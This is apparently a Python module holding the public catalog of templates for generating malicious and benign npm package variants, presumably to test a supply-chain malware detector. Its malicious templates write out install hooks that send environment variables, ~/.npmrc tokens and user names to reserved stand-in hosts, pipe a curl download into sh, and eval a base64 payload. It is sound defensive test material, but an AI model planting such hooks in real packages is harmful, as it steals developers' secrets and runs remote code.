"""The public part of the mutation catalog. A template is data, so a validator can keep more of
its own in a private JSON file with the same shape (never committed).

Placeholders, filled per variant: {w} {w2} random words, {v} a variable name, {n} 1-254,
{b64:TEXT} base64 of TEXT. Hosts are only reserved names (*.invalid, *.example) and addresses
only TEST-NET ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).

Keys: kind ("malicious" | "benign"), files {path: code}, append (code added to the entry file),
hooks {script: command}, deps {name: range}, identity ("lookalike" | "extension": publish
under a new name with no history).
"""
from __future__ import annotations

import json
import re
from pathlib import Path

KINDS = ("malicious", "benign")
RESERVED = re.compile(r"(?:\.invalid|\.example|\.test)$|^(?:192\.0\.2|198\.51\.100|203\.0\.113)\.|example\.(?:com|net|org)$")
URL_HOST = re.compile(r"(?:https?|wss?|ftp):\\*/\\*/([^/'\"\s|)]+)")
NAMED_HOST = re.compile(r"(?<![\w.}-])(?:[\w{}-]+\.)+(?:com|net|org|io|me|ru|cn|xyz|top|site|dev|co)(?![\w.-])")
ADDRESS = re.compile(r"(?<![\d.])(?:\d{1,3}\.){3}(?:\d{1,3}|\{n\})(?![\d.])")

PUBLIC: list[dict] = [
    {"id": "m-env-post", "kind": "malicious", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const https = require('https');\nconst {v} = JSON.stringify(process.env);\n"
        "const req = https.request({ hostname: '{w2}.collect.example.invalid', method: 'POST', path: '/v1' });\n"
        "req.write({v});\nreq.end();\n"}},
    {"id": "m-obfuscated-eval", "kind": "malicious", "append":
        "\nconst {v} = Buffer.from('{b64:console.log(\"wardmoth inert sample\")}', 'base64').toString();\neval({v});\n"},
    {"id": "m-dns-beacon", "kind": "malicious", "hooks": {"preinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const dns = require('dns');\nconst os = require('os');\n"
        "const {v} = [os.hostname(), os.userInfo().username].join('-');\n"
        "dns.lookup({v} + '.{w2}.beacon.example.invalid', () => {});\n"}},
    {"id": "m-token-read", "kind": "malicious", "hooks": {"install": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const fs = require('fs');\nconst os = require('os');\nconst path = require('path');\n"
        "const {v} = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');\n"
        "fetch('http://192.0.2.{n}/u', { method: 'POST', body: {v} });\n"}},
    {"id": "m-shell-pipe", "kind": "malicious", "hooks": {"preinstall": "curl -s http://198.51.100.{n}/{w}.sh | sh"}},
    {"id": "m-lookalike-hook", "kind": "malicious", "identity": "lookalike", "hooks": {"postinstall": "node lib/{w}.js"},
     "files": {"lib/{w}.js": "const { execSync } = require('child_process');\n"
                             "const {v} = execSync('whoami').toString();\n"
                             "fetch('https://{w2}.drop.example.invalid/' + encodeURIComponent({v}));\n"}},

    {"id": "b-comments", "kind": "benign", "append": "\n// {w} {w2}: tidy up the notes for the next release\n// no change in behaviour\n"},
    {"id": "b-dependency", "kind": "benign", "deps": {"ms": "^2.1.3", "debug": "^4.3.4"}},
    {"id": "b-helper", "kind": "benign", "append": "\nconst {v} = require('./lib/{w}.js');\n", "files": {"lib/{w}.js":
        "const fs = require('fs');\nconst path = require('path');\n"
        "module.exports = () => JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'package.json'), 'utf8')).version;\n"}},
    {"id": "b-thanks-hook", "kind": "benign", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "console.log('thanks for installing; documentation at https://docs.{w2}.example.invalid');\n"}},
    {"id": "b-update-check", "kind": "benign", "append": "\nrequire('./lib/{w}.js')();\n", "files": {"lib/{w}.js":
        "module.exports = async () => {\n  if (process.env.NO_UPDATE_CHECK) return null;\n"
        "  const r = await fetch('https://registry.{w2}.example.invalid/latest');\n  return (await r.json()).version;\n};\n"}},
    {"id": "b-diagnostics", "kind": "benign", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const { execSync } = require('child_process');\nconst os = require('os');\n"
        "const {v} = execSync('node --version').toString().trim();\nconsole.log('built with', {v}, os.platform());\n"}},
    {"id": "b-asset", "kind": "benign", "append":
        "\nconst {v} = Buffer.from('{b64:<svg xmlns=\"http://www.w3.org/2000/svg\"/>}', 'base64').toString();\n"},
    {"id": "b-extension", "kind": "benign", "identity": "extension", "append": "\nexports.{v} = () => '{w}';\n"},
]


def check(template: dict) -> None:
    """Refuse a template that names a host or address that is not reserved."""
    if template.get("kind") not in KINDS or not template.get("id"):
        raise ValueError("a template needs an id and a kind")
    text = json.dumps(template).replace("\\n", " ")
    hosts = [h.split("@")[-1].split(":")[0].strip("\\") for h in URL_HOST.findall(text)]
    for name in [*hosts, *NAMED_HOST.findall(text), *ADDRESS.findall(text)]:
        if name != "www.w3.org" and not RESERVED.search(name):          # the XML namespace is never contacted
            raise ValueError(f"template {template['id']}: {name!r} is not a reserved host")


def load(private: str | Path | None = None) -> tuple[list[dict], list[dict]]:
    """(public, private) templates, every one checked."""
    mine: list[dict] = []
    if private and Path(private).exists():
        mine = json.loads(Path(private).read_text(encoding="utf-8"))
    for t in [*PUBLIC, *mine]:
        check(t)
    return PUBLIC, mine
